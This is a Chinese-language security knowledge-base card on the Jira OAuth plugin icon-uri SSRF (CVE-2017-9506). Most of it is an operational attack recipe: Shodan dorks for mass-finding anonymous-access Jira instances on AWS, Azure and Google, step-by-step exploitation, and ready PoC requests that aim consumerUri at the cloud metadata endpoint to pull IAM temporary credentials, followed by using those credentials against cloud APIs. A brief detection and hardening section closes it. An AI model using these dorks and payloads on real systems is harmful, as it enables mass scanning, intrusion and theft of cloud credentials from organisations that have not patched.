---
id: web-generic-ssrf-jira-oauth-icon-uri-consumeruri-ssrf
title: 'Jira OAuth 插件 icon-uri 的 consumerUri 未授权 SSRF（CVE-2017-9506）：Shodan 用 X-AUSERNAME: anonymous 测绘公网实例，直读云元数据'
type: scenario
domain: web
path: web/generic/ssrf
technique: jira-oauth-icon-uri-consumeruri-ssrf
tags:
- ssrf
- jira
- atlassian
- oauth
- cloud-metadata
- aws-imds
- shodan
- dork
- unauthenticated
- cve-2017-9506
cve:
- CVE-2017-9506
affected_versions: Jira < 7.3.5
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1367
  verified_at: '2026-12-18T15:57:51+08:00'
  notes: '已对照原文核对：端点 /plugins/servlet/oauth/users/icon-uri?consumerUri=、Jira<7.3.5、Shodan dork X-AUSERNAME: anonymous 与 4 万+ 结果（图 03 为 41,862）、AWS 元数据多路径实例与原文一致；原文未直接写出 CVE 编号，CVE-2017-9506 与库内同端点目录卡记载一致；--force 理由（目录卡仅 canary 一行，本卡为公网直连+元数据利用独立场景）成立。'
url: /docs/web/generic/ssrf/web-generic-ssrf-jira-oauth-icon-uri-consumeruri-ssrf/
draft: false
kb_aliases:
- Jira icon-uri SSRF
- Jira consumerUri SSRF
- CVE-2017-9506
- Jira OAuth icon SSRF
- Atlassian consumerUri 任意 URL 请求
- Jira 未授权 SSRF 读云元数据
- Jira X-AUSERNAME anonymous 指纹
---

## 一句话结论

Jira 的 OAuth 插件 servlet `/plugins/servlet/oauth/users/icon-uri` 把 `consumerUri` 参数当作远程图标 URL 去抓取且未做内网/协议校验（CVE-2017-9506，Jira < 7.3.5），未认证即可让服务器请求任意地址；用 Shodan 头字段 `X-AUSERNAME: anonymous` 可筛出允许匿名访问的公网 Jira 实例，把 `consumerUri` 指向 `169.254.169.254` 云元数据即可窃取实例临时凭据。

## 原理

- `icon-uri` 是 Atlassian OAuth 插件渲染 OAuth consumer 图标的功能：`consumerUri` 由请求方提供，服务端用它去拉取图标内容并回显给浏览器。
- 服务端在发起请求前没有限制目标主机/协议（不阻止回环、私网、链路本地地址），因此这是一个「URL 完全可控、可回显」的未授权 SSRF。
- 为什么 Shodan dork 是 `X-AUSERNAME: anonymous`：Jira 在允许匿名访问时，对匿名请求的响应会带上 `X-AUSERNAME: anonymous` 响应头；Shodan 会索引 HTTP 响应头，用该字段可筛出允许匿名访问的公网 Jira（该字段在 Shodan 上命中约 4.1 万条），再加 `org:"Amazon.com"`、`org:"Microsoft Azure"`、`org:"google"` 等按云厂商/机构过滤。
- 读云元数据：把 `consumerUri` 设为 `http://169.254.169.254/latest/meta-data/...`，Jira 所在实例的 IMDS（v1）会返回元数据；对 `/latest/meta-data/iam/security-credentials/<role>` 可得 AccessKeyId/SecretAccessKey/Token。文中列举的探测目标包括 `/latest/`、`/latest/meta-data`、`/latest/meta-data/profile`、`iam/security-credentials/SystemsManagerRole`、`identity-credentials/ec2/security-credentials/ec2-instance`、`iam/security-credentials/BitbucketRole`。
- 因为请求从实例本机发出，恰好满足 IMDS「仅本机可达」的信任条件；又因为有回显，无需 OOB 基础设施即可看到响应。

## 触发条件

- Jira Server/Data Center 版本 < 7.3.5（或未修复对应 CVE 的 Atlassian 产品），且 OAuth 插件 servlet 可访问。
- 站点允许匿名访问（Shodan 指纹 `X-AUSERNAME: anonymous`），或攻击者持有任意低权限账号。
- 目标部署在云上（如 AWS EC2）且 IMDSv1 可用，或内网存在其他敏感 HTTP 服务。
- 回显内容未被 CSP/网关过滤（一般直接用浏览器或 curl 带出）。

## 利用步骤

1. 资产发现：Shodan 搜 `X-AUSERNAME: anonymous`（可加 `org:"Amazon.com"`、`org:"Microsoft Azure"`、`org:"google"`），或用路径特征 `inurl:plugins/servlet/oauth/users/icon-uri` 搜。
2. 确认端点：请求 `https://<host>/plugins/servlet/oauth/users/icon-uri?consumerUri=https://<your-canary>/` 或 `...consumerUri=https://www.google.com`，看服务端是否回连/回显抓取内容。
3. 内网/元数据探测：换 `consumerUri=http://169.254.169.254/latest/meta-data/` 读目录列表，再读 `iam/security-credentials/<role>` 拿临时凭证；也可用它探测内网端口与服务。
4. 用凭证调用云 API（如 sts get-caller-identity、列举桶）验证权限。

## PoC

```
GET /plugins/servlet/oauth/users/icon-uri?consumerUri=http://169.254.169.254/latest/meta-data/ HTTP/1.1
Host: <jira-host>

GET /plugins/servlet/oauth/users/icon-uri?consumerUri=http://169.254.169.254/latest/meta-data/iam/security-credentials/<role> HTTP/1.1
Host: <jira-host>

GET /plugins/servlet/oauth/users/icon-uri?consumerUri=http://169.254.169.254/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance HTTP/1.1
Host: <jira-host>
```

Shodan dork：

```
X-AUSERNAME: anonymous
X-AUSERNAME: anonymous org:"Amazon.com"
X-AUSERNAME: anonymous org:"Microsoft Azure"
```

## 变体与关联

- 同一 OAuth 插件 servlet 也存在于 Confluence、Bamboo、Bitbucket、Crowd、Crucible/Fisheye 等 Atlassian 产品（各有修复版本，见 [[web-generic-ssrf-internal-service-canary-endpoint-catalog]]）。
- 变体：Jira 另一条未授权 SSRF 是 `/plugins/servlet/gadgets/makeRequest`（CVE-2019-8451，Jira < 8.4.0），用 userinfo 混淆绕过校验（同一目录卡有记录）。
- 变体：`consumerUri` 换成任意内网 HTTP 地址做内网探测；也可用 `file://` 等协议试探（视版本/插件实现）。
- 关联：[[web-generic-ssrf-internal-service-canary-endpoint-catalog]] —— 该端点列入盲 SSRF canary 端点表。
- 边界：Jira ≥ 7.3.5 或插件已修复/停用；禁用匿名访问；实例无出网权限或已启用 IMDSv2 时退化为盲探测。

## 检测与防御

- 升级 Jira/Atlassian 产品到修复版本（Jira ≥ 7.3.5）；不需要 OAuth 插件时停用。
- 对所有服务端拉取 URL 的功能做协议与目标 IP 校验（禁止回环/私网/链路本地/元数据段），使用出站代理白名单。
- EC2 上强制 IMDSv2（`HttpTokens=required`）并限制 hop limit，降低 SSRF 读元数据的危害。
- 检测：访问日志中 `oauth/users/icon-uri` 的 `consumerUri` 指向 169.254.169.254 或内网 IP/端口；Jira 向云元数据地址发起的出站请求（VPC flow logs）。
